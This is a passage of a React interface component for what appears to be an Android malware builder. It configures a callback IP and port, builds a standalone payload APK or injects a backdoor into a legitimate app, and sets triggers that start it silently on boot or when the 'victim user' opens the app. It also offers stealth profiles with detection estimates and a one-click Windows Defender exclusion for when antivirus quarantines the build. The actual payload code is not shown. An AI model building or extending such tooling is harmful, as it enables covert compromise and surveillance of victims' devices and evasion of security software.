                          {detectedInterface || 'Active'}: {serverIp}
                        </button>
                      ) : null}
                      <button
                        type="button"
                        className={`payload-chip ${serverIp === '127.0.0.1' ? 'active' : ''}`}
                        onClick={() => {
                          setServerIp('127.0.0.1');
                          setDetectedInterface('Localhost');
                        }}
                        disabled={building}
                      >
                        127.0.0.1 (Localhost)
                      </button>
                    </>
                  )}
                  {networkMode === 'public' && publicIp && (
                    <button
                      type="button"
                      className={`payload-chip ${serverIp === publicIp ? 'active' : ''}`}
                      onClick={() => {
                        setServerIp(publicIp);
                        setDetectedInterface('Public IP (WAN)');
                      }}
                      disabled={building}
                      style={{
                        borderColor: serverIp === publicIp ? 'rgba(99, 102, 241, 0.6)' : undefined,
                        background: serverIp === publicIp ? 'rgba(99, 102, 241, 0.15)' : undefined,
                      }}
                    >
                      <Globe size={11} /> WAN: {publicIp}
                    </button>
                  )}
                </div>
              </div>

              {/* Port Selector */}
              <div className="payload-field-wrap">
                <label className="payload-field-label">
                  <span>Listen Port</span>
                  <span style={{ fontFamily: 'var(--font-mono)', fontSize: 10 }}>1025-65535</span>
                </label>
                <div className="hud-bracket-input-wrap">
                  <span className="input-bracket tl">+</span>
                  <span className="input-bracket tr">+</span>
                  <span className="input-bracket bl">+</span>
                  <span className="input-bracket br">+</span>
                  <input
                    className="glass-input hud-input"
                    type="number"
                    value={serverPort}
                    onChange={(e) => setServerPort(e.target.value)}
                    placeholder="42474"
                    min={1025}
                    max={65535}
                    disabled={building}
                  />
                </div>
                <div className="payload-preset-chips">
                  {[42474, 8080, 8443, 9001].map((p) => (
                    <button
                      key={p}
                      type="button"
                      className={`payload-chip ${Number(serverPort) === p ? 'active' : ''}`}
                      onClick={() => setServerPort(String(p))}
                      disabled={building}
                    >
                      {p}
                    </button>
                  ))}
                </div>
              </div>
            </div>
          </div>

          {/* STEP 2: DEPLOYMENT MODE & TARGET BINDING */}
          <div className="payload-glass-card hud-card">
            <span className="hud-card-corner tl">+</span>
            <span className="hud-card-corner tr">+</span>
            <span className="hud-card-corner bl">+</span>
            <span className="hud-card-corner br">+</span>

            <div className="payload-card-header">
              <div className="payload-card-title">
                <Layers size={15} style={{ color: 'var(--text-primary)' }} />
                <span>DEPLOYMENT ARCHITECTURE</span>
              </div>
              <span className="payload-card-step-num">STEP 2</span>
            </div>

            {/* Mode Switcher Tabs */}
            <div className="payload-mode-tabs">
              <button
                type="button"
                className={`payload-mode-tab ${!bindEnabled ? 'active' : ''}`}
                onClick={() => setBindEnabled(false)}
                disabled={building}
              >
                <FileCode size={14} />
                <span>Standalone Payload APK</span>
              </button>
              <button
                type="button"
                className={`payload-mode-tab ${bindEnabled ? 'active' : ''}`}
                onClick={() => setBindEnabled(true)}
                disabled={building}
              >
                <Shield size={14} />
                <span>Inject into Existing APK</span>
              </button>
            </div>

            {/* Target APK Picker when Bind is enabled */}
            {bindEnabled && (
              <>
                <div className="target-apk-box">
                  <div className="target-apk-info">
                    <div className="target-apk-icon">
                      <FolderOpen size={18} />
                    </div>
                    <div style={{ minWidth: 0, flex: 1 }}>
                      <div className="target-apk-path" title={targetApk || 'No target APK selected'}>
                        {targetApk ? targetApk.split(/[/\\]/).pop() : 'No Target APK Selected'}
                      </div>
                      <div className="target-apk-sub">
                        {targetApk ? targetApk : 'Select legitimate Android application to inject backdoor'}
                      </div>
                    </div>
                  </div>

                  <button
                    type="button"
                    className="glass-btn primary"
                    onClick={handleBrowseApk}
                    disabled={building}
                    style={{ padding: '6px 12px', fontSize: 11, flexShrink: 0 }}
                  >
                    <FolderOpen size={12} />
                    <span>{targetApk ? 'Change APK' : 'Browse APK'}</span>
                  </button>
                </div>

                {/* Hook Execution Trigger */}
                <div className="payload-field-wrap">
                  <label className="payload-field-label">
                    <span>Hook Execution Trigger</span>
                    <span>Activation point</span>
                  </label>

                  <div className="hook-method-options">
                    <div
                      className={`hook-card ${bindMethod === 'BOOT' ? 'active' : ''}`}
                      onClick={() => !building && setBindMethod('BOOT')}
                    >
                      <div className="hook-title">
                        <CheckCircle2 size={13} style={{ color: bindMethod === 'BOOT' ? 'var(--text-primary)' : 'var(--text-muted)' }} />
                        <span>On System Boot</span>
                      </div>
                      <div className="hook-desc">
                        Hooks RECEIVE_BOOT_COMPLETED. Silently initializes daemon in background upon reboot.
                      </div>
                    </div>

                    <div
                      className={`hook-card ${bindMethod === 'ACTIVITY' ? 'active' : ''}`}
                      onClick={() => !building && setBindMethod('ACTIVITY')}
                    >
                      <div className="hook-title">
                        <CheckCircle2 size={13} style={{ color: bindMethod === 'ACTIVITY' ? 'var(--text-primary)' : 'var(--text-muted)' }} />
                        <span>On Launcher Launch</span>
                      </div>
                      <div className="hook-desc">
                        Triggers when target app main activity is launched by victim user.
                      </div>
                    </div>
                  </div>
                </div>
              </>
            )}
          </div>

          {/* STEP 3: STEALTH & CAPABILITY PROFILES */}
          <div className="payload-glass-card hud-card">
            <span className="hud-card-corner tl">+</span>
            <span className="hud-card-corner tr">+</span>
            <span className="hud-card-corner bl">+</span>
            <span className="hud-card-corner br">+</span>

            <div className="payload-card-header">
              <div className="payload-card-title">
                <Sparkles size={15} style={{ color: 'var(--text-primary)' }} />
                <span>STEALTH TUNING & PERMISSIONS</span>
              </div>
              <span className="payload-card-step-num">STEP 3</span>
            </div>

            {/* Quick Profile Presets */}
            <div className="stealth-profiles-row">
              {Object.entries(STEALTH_PROFILES).map(([key, profile]) => {
                const isProfileActive = activeProfile === key;
                return (
                  <button
                    key={key}
                    type="button"
                    className={`stealth-pill ${isProfileActive ? 'active' : ''}`}
                    onClick={() => {
                      if (building) return;
                      setEnabledModules(profile.modules);
                      setActiveProfile(key);
                    }}
                    disabled={building}
                  >
                    <div className="stealth-pill-radio">
                      <span className={`radio-indicator ${isProfileActive ? 'checked' : ''}`} />
                      <div className="stealth-pill-label">{profile.label}</div>
                    </div>
                    <div className="stealth-pill-meta">{profile.estimatedDetection}</div>
                  </button>
                );
              })}
            </div>

            {/* Risk Meter Deck */}
            <div className={`risk-meter-deck ${riskTier}`}>
              <div className="flex items-center gap-6">
                <Shield size={14} />
                <span>{riskLabel}</span>
              </div>
              <span style={{ fontFamily: 'var(--font-mono)' }}>{totalPermsCount} Permissions Active</span>
            </div>

            {/* Granular Modules Grid */}
            <div className="payload-modules-grid">
              {PERMISSION_MODULES.map((mod) => {
                const isSelected = enabledModules.includes(mod.id);
                return (
                  <div
                    key={mod.id}
                    className={`payload-mod-card ${isSelected ? 'selected' : ''} ${mod.required ? 'locked' : ''}`}
                    onClick={() => {
                      if (mod.required || building) return;
                      setActiveProfile(null);
                      setEnabledModules((prev) =>
                        prev.includes(mod.id)
                          ? prev.filter((id) => id !== mod.id)
                          : [...prev, mod.id]
                      );
                    }}
                  >
                    {renderModuleIcon(mod.icon)}
                    <div className="payload-mod-info">
                      <div className="payload-mod-name-row">
                        <span>{mod.label}</span>
                      </div>
                      <div className="payload-mod-desc">{mod.description}</div>
                    </div>
                    <div className={`payload-mod-checkbox ${isSelected ? 'checked' : ''}`}>
                      {isSelected ? '■' : ''}
                    </div>
                  </div>
                );
              })}
            </div>
          </div>

          {/* ANDROID COMPATIBILITY MATRIX */}
          <div className="payload-glass-card hud-card" style={{ marginTop: 0 }}>
            <span className="hud-card-corner tl">+</span>
            <span className="hud-card-corner tr">+</span>
            <span className="hud-card-corner bl">+</span>
            <span className="hud-card-corner br">+</span>

            <div className="payload-card-header">
              <div className="payload-card-title">
                <Shield size={15} style={{ color: 'var(--text-primary)' }} />
                <span>ANDROID COMPATIBILITY</span>
              </div>
              <span className="payload-card-step-num">STEP 4</span>
            </div>

            <div style={{
              display: 'grid',
              gridTemplateColumns: 'repeat(auto-fill, minmax(140px, 1fr))',
              gap: 6,
              marginBottom: 10,
            }}>
              {[
                { ver: 'Android 7–8', api: '24–27', prob: 95, scheme: 'v1+v2', color: '#4ade80' },
                { ver: 'Android 9–10', api: '28–29', prob: 97, scheme: 'v1+v2', color: '#4ade80' },
                { ver: 'Android 11–12', api: '30–32', prob: 96, scheme: 'v1+v2', color: '#4ade80' },
                { ver: 'Android 13', api: '33', prob: 94, scheme: 'v1+v2', color: '#4ade80' },
                { ver: 'Android 14', api: '34', prob: 92, scheme: 'v2 req', color: '#4ade80' },
                { ver: 'Android 15+', api: '35+', prob: 88, scheme: 'v2+ req', color: '#facc15' },
              ].map((v) => (
                <div key={v.ver} style={{
                  background: 'rgba(255,255,255,0.02)',
                  border: '1px solid rgba(255,255,255,0.06)',
                  borderRadius: 8,
                  padding: '8px 10px',
                  position: 'relative',
                  overflow: 'hidden',
                }}>
                  <div style={{
                    position: 'absolute', bottom: 0, left: 0,
                    height: 2, background: v.color,
                    width: `${v.prob}%`, opacity: 0.6,
                    borderRadius: '0 2px 0 0',
                  }} />
                  <div style={{
                    fontSize: 11, fontWeight: 600,
                    color: 'var(--text-primary)', marginBottom: 2,
                  }}>{v.ver}</div>
                  <div style={{
                    display: 'flex', justifyContent: 'space-between',
                    alignItems: 'center', gap: 4,
                  }}>
                    <span style={{
                      fontSize: 10, color: 'var(--text-muted)',
                      fontFamily: 'var(--font-mono)',
                    }}>API {v.api}</span>
                    <span style={{
                      fontSize: 11, fontWeight: 700,
                      color: v.color,
                      fontFamily: 'var(--font-mono)',
                    }}>{v.prob}%</span>
                  </div>
                </div>
              ))}
            </div>

            <div style={{
              padding: '8px 10px',
              background: 'rgba(74, 222, 128, 0.06)',
              border: '1px solid rgba(74, 222, 128, 0.15)',
              borderRadius: 6,
              fontSize: 11,
              color: 'var(--text-secondary)',
              lineHeight: 1.5,
            }}>
              <div style={{ display: 'flex', alignItems: 'center', gap: 6, marginBottom: 4 }}>
                <CheckCircle2 size={12} style={{ color: '#4ade80', flexShrink: 0 }} />
                <span style={{ fontWeight: 600, color: '#4ade80' }}>Optimized for Android 14+ (API 34)</span>
              </div>
              <div style={{ paddingLeft: 18, color: 'var(--text-muted)', fontSize: 10 }}>
                targetSdk=34 · v1+v2 signing · foregroundServiceType declared · POST_NOTIFICATIONS ·
                READ_MEDIA_* (API 33+) · Package name randomization · networkSecurityConfig
              </div>
            </div>
          </div>

          {/* SYNTHESIZE ACTION BUTTON */}
          <div className="synthesize-action-wrapper">
            <span className="btn-bracket tl">┌</span>
            <span className="btn-bracket tr">┐</span>
            <span className="btn-bracket bl">└</span>
            <span className="btn-bracket br">┘</span>
            <button
              type="button"
              className="synthesize-action-btn"
              onClick={handleBuild}
              disabled={building}
            >
              {building ? (
                <>
                  <div className="spinner" style={{ width: 18, height: 18, borderWidth: 2 }} />
                  <span>Synthesizing Binary Payload...</span>
                </>
              ) : (
                <>
                  <Hammer size={18} />
                  <span>Synthesize Payload APK</span>
                </>
              )}
            </button>
          </div>
        </div>

        {/* RIGHT COLUMN: LIVE CONSOLE */}
        <div className="payload-diag-col">
          {/* Console / Terminal Deck */}
          <div className="payload-console-deck hud-card">
            <span className="hud-card-corner tl">+</span>
            <span className="hud-card-corner tr">+</span>
            <span className="hud-card-corner bl">+</span>
            <span className="hud-card-corner br">+</span>

            <div className="payload-console-header">
              <div className="payload-console-title">
                <TerminalSquare size={13} style={{ color: 'var(--text-primary)' }} />
                <span>BUILD TELEMETRY STREAM</span>
              </div>

              <div className="payload-console-actions">
                <button
                  type="button"
                  className="glass-btn-xs"
                  onClick={handleCopyLogs}
                  title="Copy terminal logs"
                >
                  {copied ? <Check size={11} style={{ color: 'var(--text-primary)' }} /> : <Copy size={11} />}
                  <span>{copied ? 'Copied' : 'Copy'}</span>
                </button>

                <button
                  type="button"
                  className="glass-btn-xs"
                  onClick={handleClearLogs}
                  title="Clear console"
                >
                  <Trash2 size={11} />
                </button>
              </div>
            </div>

            <div ref={termRef} className="payload-console-body">
              {terminalLines.map((line, i) => (
                <div key={i} style={{ color: line.color || 'var(--text-terminal)', wordBreak: 'break-word' }}>
                  {line.link ? (
                    <span
                      style={{ cursor: 'pointer', textDecoration: 'underline', color: 'var(--accent-primary)' }}
                      title={`Open ${line.link}`}
                      onClick={() => handleOpenFolder(line.link!)}
                    >
                      {line.text}
                    </span>
                  ) : (
                    line.text || '\u00A0'
                  )}
                </div>
              ))}
            </div>

            {/* Windows Defender Whitelist Action Banner */}
            {defenderBlocked && (
              <div style={{ padding: '0 16px 14px' }}>
                <div style={{
                  padding: '12px 14px',
                  borderRadius: '10px',
                  background: 'rgba(239, 68, 68, 0.12)',
                  border: '1px solid rgba(239, 68, 68, 0.3)',
                  display: 'flex',
                  alignItems: 'center',
                  justifyContent: 'space-between',
                  gap: '12px',
                }}>
                  <div style={{ display: 'flex', alignItems: 'center', gap: '10px' }}>
                    <ShieldAlert size={22} style={{ color: 'var(--accent-red)', flexShrink: 0 }} />
                    <div>
                      <div style={{ fontWeight: 600, color: '#fca5a5', fontSize: '13px' }}>
                        Windows Defender Blocked Compilation
                      </div>
                      <div style={{ fontSize: '11px', color: 'rgba(252, 165, 165, 0.8)', marginTop: '2px' }}>
                        Antivirus quarantined classes.dex during packaging. Whitelist the folder with one click.
                      </div>
                    </div>
                  </div>
                  <button
                    type="button"
                    onClick={handleAddDefenderExclusion}
                    disabled={excludingDefender}
                    className="glass-btn"
                    style={{
                      background: 'var(--accent-red)',
                      color: '#fff',
                      borderColor: 'transparent',
                      padding: '6px 12px',
                      fontSize: '11px',
                      flexShrink: 0,
                      display: 'flex',
                      alignItems: 'center',
                      gap: '6px'
                    }}
                  >
                    <ShieldCheck size={13} />
                    <span>{excludingDefender ? 'Requesting UAC...' : 'Whitelist in Defender'}</span>
                  </button>
                </div>
              </div>
            )}

            {/* Completed Output Highlight Badge */}
            {completedArtifact && (
              <div style={{ padding: '0 16px 14px' }}>
                <div className="payload-artifact-badge">
                  <div className="artifact-info">
                    <span className="artifact-name">
                      <CheckCircle2 size={15} />
                      {completedArtifact.fileName} Ready
                    </span>
                    <span className="artifact-path">
                      {completedArtifact.outputPath}
                    </span>
                  </div>

                  <button
                    type="button"
                    className="glass-btn primary"
                    onClick={() => handleOpenFolder(completedArtifact.outputPath || completedArtifact.outputDir)}
                    style={{ padding: '6px 12px', fontSize: 11, flexShrink: 0 }}
                    title="Open Output folder and select APK in Windows Explorer"
                  >
                    <ExternalLink size={12} />
                    <span>Open in Explorer</span>
                  </button>
                </div>
              </div>
            )}
          </div>
        </div>
      </div>
    </div>
  );
}
